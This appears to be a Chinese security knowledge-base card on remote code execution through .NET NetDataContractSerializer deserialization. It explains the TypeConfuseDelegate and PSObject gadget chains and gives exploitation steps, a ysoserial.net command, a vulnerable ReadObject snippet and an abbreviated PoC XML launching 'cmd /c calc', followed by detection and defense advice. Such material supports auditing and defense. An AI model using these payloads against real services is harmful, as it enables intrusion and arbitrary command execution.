---
id: web-dotnet-deser-netdatacontractserializer-ztype-typeconfusedelegate-rce
title: NetDataContractSerializer z:Type 类型注入：XML 自带 CLR 类型信息，TypeConfuseDelegate（SortedSet 委托混淆）反序列化即 Process.Start；PSObject 链仅限未打 CVE-2017-8565
type: scenario
domain: web
path: web/dotnet/deserialization
technique: netdatacontractserializer-ztype-typeconfusedelegate-rce
tags:
- dotnet
- deserialization
- netdatacontractserializer
- datacontractserializer
- wcf
- typeconfusedelegate
- sortedset
- psobject
- delegate
- ysoserial
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V904
  verified_at: '2026-11-17T13:30:50+08:00'
  notes: 已对照原文与9张截图核对：z:Type/z:Assembly 类型注入机制、TypeConfuseDelegate XML PoC（SortedSet/ComparisonComparer/DelegateSerializationHolder、Items=/c calc,cmd）、ReadObject 入口代码均与原文一致；PSObject 链（CliXml→PSSerializer.Deserialize→ReadOneObject→CimInstance→RehydrateCimInstanceProperty→TryConvertTo<Type>→ConvertEnumerableToArray→ConvertTo→FigureConversion→FigureParseConversion→XamlReader.Parse）与图02-09逐帧一致，CVE-2017-8565 补丁限制（2017-07-11）表述正确。原文另仅点名 ActivitySurrogateDisableTypeCheck/AxHostState 等 yso gadget，未展开，卡未收录不属错误。dedup 除自匹配外无 duplicate，与 TypeConfuseDelegate 本体卡/PSObject 本体卡为 入口×gadget 组合关系，dedup_review 成立；原文未给受影响版本，未设 versions；未复现。
url: /docs/web/dotnet/deserialization/web-dotnet-deser-netdatacontractserializer-ztype-typeconfusedelegate-rce/
draft: false
kb_aliases:
- NetDataContractSerializer 反序列化
- NetDataContractSerializer z:Type
- z:Assembly CLR 类型
- yso NetDataContractSerializer
- TypeConfuseDelegate NetDataContractSerializer
- PSObject NetDataContractSerializer
- WCF 反序列化
---

## 一句话结论

`NetDataContractSerializer` 与 `DataContractSerializer` 的关键区别是前者把 CLR 类型信息（`z:Type`、`z:Assembly`）直接写进 XML，反序列化时按 XML 里声明的类型还原对象；因此只要应用用它对攻击者可控的 XML 调用 `ReadObject`，就能用 ysoserial.net 的 `TypeConfuseDelegate` 载荷（`SortedSet<string>` + `ComparisonComparer` + `DelegateSerializationHolder`）在反序列化插入元素触发比较时，经类型混淆的多播委托调用 `Process.Start("cmd","/c calc")` 执行命令；`PSObject` 载荷同样可用于该 formatter，但要求目标未安装 CVE-2017-8565 补丁（2017-07-11 发布），限制更严。

## 原理

- **formatter 定位**：`NetDataContractSerializer` 位于 `System.Runtime.Serialization`，实现 `XmlObjectSerializer` 与 `IFormatter`，同样用于 WCF 消息的序列化/反序列化；它可处理 `[DataContract]`、`[Serializable]` 与实现 `ISerializable` 的类型，并提供 `SerializationBinder`、`ISurrogateSelector`、`StreamingContext`、`maxItemsInObjectGraph`、`FormatterAssemblyStyle` 等构造函数参数/属性。
- **与 DataContractSerializer 的区别**：`NetDataContractSerializer` 序列化的 XML 中带 `z:Type`（类型名）与 `z:Assembly`（程序集）属性，反序列化端据此还原类型，因此要求两端具有相同的 CLR 类型；这也意味着类型选择权完全写在不可信的 XML 里。原文 demo 输出形如 `z:Type="NetDataContractDeserialize.Person" z:Assembly="NetDataContractSerializer, Version=1.0.0.0, ..."`。
- **TypeConfuseDelegate 链为什么成立**：XML 根节点声明为 `SortedSet<string>`，其 `Comparer` 字段是一个 `ComparisonComparer<string>`，内部 `_comparison` 委托通过 `DelegateSerializationHolder` 还原为一个"类型混淆"的多播委托：`method1` 指向 `String.Compare(string,string)`（返回 int），`method0` 指向 `Process.Start(string,string)`（返回 Process）。`SortedSet` 反序列化时对 `Items`（攻击者给出 `cmd` 与 `/c calc`）逐个插入并调用 `Comparer.Compare`；委托链把比较调用转发到 `Process.Start("cmd", "/c calc")`，参数与返回值类型不匹配被运行时忽略，命令就此执行（该 gadget 本身见关联卡）。
- **PSObject 链的原理（原文详述）**：`PSObject` 的反序列化构造函数取 `info.GetValue("CliXml")` 交给 `PSSerializer.Deserialize`；进入 `Deserializer.Deserialize → InternalDeserializer.ReadOneObject`，当对象是 `CimInstance` 时调用 `RehydrateCimInstance → RehydrateCimInstanceProperty`；其中 `object obj = deserializedProperty.Value;` 得到的对象（`PSObject`）经 `MaskDeserializationPrefix` 后由 `LanguagePrimitives.TryConvertTo<Type>(text2, ...)` 解析出可控的 `toType`，再走 `ConvertEnumerableToArray → LanguagePrimitives.ConvertTo → FigureConversion → FigureParseConversion`，最终执行 `toType.GetMethod("Parse", bindingAttr, null, new Type[] { typeof(string) }, null)`；当 `toType` 为 `System.Windows.Markup.XamlReader` 时命中 `XamlReader.Parse(string)`，解析 XAML 触发命令执行。原文堆栈截图显示终点即为 `XamlReader.Parse`。
- **限制与边界**：原文明确 PSObject 链要求 "Target must run a system not patched for CVE-2017-8565"（2017-07-11 补丁），打补丁的目标不可用；TypeConfuseDelegate 依赖 .NET Framework 的委托序列化反序列化行为（见关联卡边界）。`maxItemsInObjectGraph` 过小会限制对象图规模。

## 触发条件

- 应用（含 WCF 服务端）使用 `NetDataContractSerializer.ReadObject`/`Deserialize` 处理攻击者可控的 XML 流。
- 反序列化端未配置严格的序列化类型白名单（`SerializationBinder` 未限制或可绕过）；`FormatterAssemblyStyle`/类型加载路径允许 XML 指定类型。
- TypeConfuseDelegate：目标为 .NET Framework，且 `SortedSet<string>`/`ComparisonComparer`/`DelegateSerializationHolder` 可用（详情与边界见关联卡）。
- PSObject：目标未安装 CVE-2017-8565 补丁（2017-07-11 之前的状态），且 `System.Management.Automation`（PowerShell）程序集可用。

## 利用步骤

1. 审计入口：搜索 `NetDataContractSerializer`、`ReadObject`、`Deserialize`，确认 XML 来源是否可控；检查构造函数中的 `SerializationBinder`/`ISurrogateSelector`/`maxItemsInObjectGraph` 配置与 WCF 配置文件的序列化器选择。
2. 用 ysoserial.net 生成载荷：`ysoserial.exe -f NetDataContractSerializer -g TypeConfuseDelegate -c "cmd /c calc"`（原文只展示 yso 生成的 XML 与 `-f NetDataContractSerializer -g PSObject -t -c calc` 的调试用法，未给出全部命令行；此处按 yso 命名给出）。
3. 把 XML 提交给目标 `ReadObject`；`SortedSet` 还原元素时触发比较委托 → `Process.Start` 执行命令。
4. 若 TypeConfuseDelegate 被拦且目标未打 CVE-2017-8565 补丁，改用 `PSObject` 载荷（CliXml → PSSerializer → … → `XamlReader.Parse`）。
5. 验证回显/DNSlog；失败时检查是否被 Binder 白名单、maxItemsInObjectGraph 或补丁拦截。

## PoC

原文给出的反序列化入口（易受攻击调用方式）：

```csharp
FileStream fs = new FileStream("1.xml", FileMode.Open);
XmlDictionaryReader reader = XmlDictionaryReader.CreateTextReader(fs, new XmlDictionaryReaderQuotas());
NetDataContractSerializer ser = new NetDataContractSerializer();
ser.ReadObject(reader, true);   // 1.xml 完全可控即触发
```

TypeConfuseDelegate 载荷结构（全文由 ysoserial.net 生成，原文约 3.5KB，此处只保留关键节点；`z:Type`/`z:Assembly` 是类型注入点）：

```xml
<ArrayOfstring z:Type="System.Collections.Generic.SortedSet`1[[System.String, mscorlib, ...]]"
               z:Assembly="System, Version=4.0.0.0, ..." xmlns:z="...">
  <Comparer z:Type="System.Collections.Generic.ComparisonComparer`1[[System.String, ...]]">
    <_comparison z:FactoryType="a:DelegateSerializationHolder" z:Type="System.DelegateSerializationHolder">
      <Delegate>
        <a:methodName>Start</a:methodName>
        <a:targetTypeName>System.Diagnostics.Process</a:targetTypeName>
        <a:methodName>Compare</a:methodName>
        <a:targetTypeName>System.String</a:targetTypeName>
        ...
      </Delegate>
    </_comparison>
  </Comparer>
  <Items>
    <string>/c calc</string>
    <string>cmd</string>
  </Items>
</ArrayOfstring>
```

## 变体与关联

- 关联 [[web-dotnet-deser-typeconfusedelegate-sortedset-delegate-confusion]]：TypeConfuseDelegate gadget 本体（BinaryFormatter 形态）的完整原理与边界；本卡是其在 NetDataContractSerializer XML 形态下的入口与 `z:Type` 表达。
- 关联 [[web-dotnet-deser-psobject-clixml-psserializer-xamlreader]]：PSObject → PSSerializer.Deserialize → XamlReader.Parse 链本体；本卡补充其在 NetDataContractSerializer 下的触发条件与 CVE-2017-8565 补丁限制。
- 关联 [[web-dotnet-deser-datacontractjsonserializer-type-windowsprincipal-rce]]：同系列 formatter（DataContractJsonSerializer）的类型注入卡，二者审计点一致（type/已知类型/Binder/Surrogate）。
- 变体：`SerializationBinder`/`ISurrogateSelector` 属性或构造函数参数若做黑名单，可参考 Binder 绕过技巧（[[web-dotnet-deser-binaryformatter-serializationbinder-bypass]]）；`IDataContractSurrogate` 审计点见同系列卡。
- 边界：DataContractSerializer（不带类型信息）默认不按 XML 指定类型，需配合 `DataContractResolver` 才能做类型注入；NetDataContractSerializer 类型信息始终随 XML，风险面更大。

## 检测与防御

- 检测：XML 中出现 `z:Type`/`z:Assembly` 指向 `SortedSet`、`ComparisonComparer`、`DelegateSerializationHolder`、`PSObject`、`XamlReader`、`Process` 等危险类型；反序列化异常堆栈含 `NetDataContractSerializer`、`LanguagePrimitives.FigureParseConversion`、`XamlReader.Parse`。
- 防御：不要用 `NetDataContractSerializer` 处理不可信输入（WCF 中改用 `DataContractSerializer` + 显式 known types）；必须使用时配置严格 `SerializationBinder` 白名单并限制 `maxItemsInObjectGraph`；及时安装 CVE-2017-8565 等历史补丁；禁用 `BinaryFormatter` 与 XAML 解析路径上的危险类型。
- 审计：全局搜索 `NetDataContractSerializer` 与 WCF `netDataContractSerializer` 配置；检查 XML 输入来源、Binder/Surrogate 实现与对象图上限。
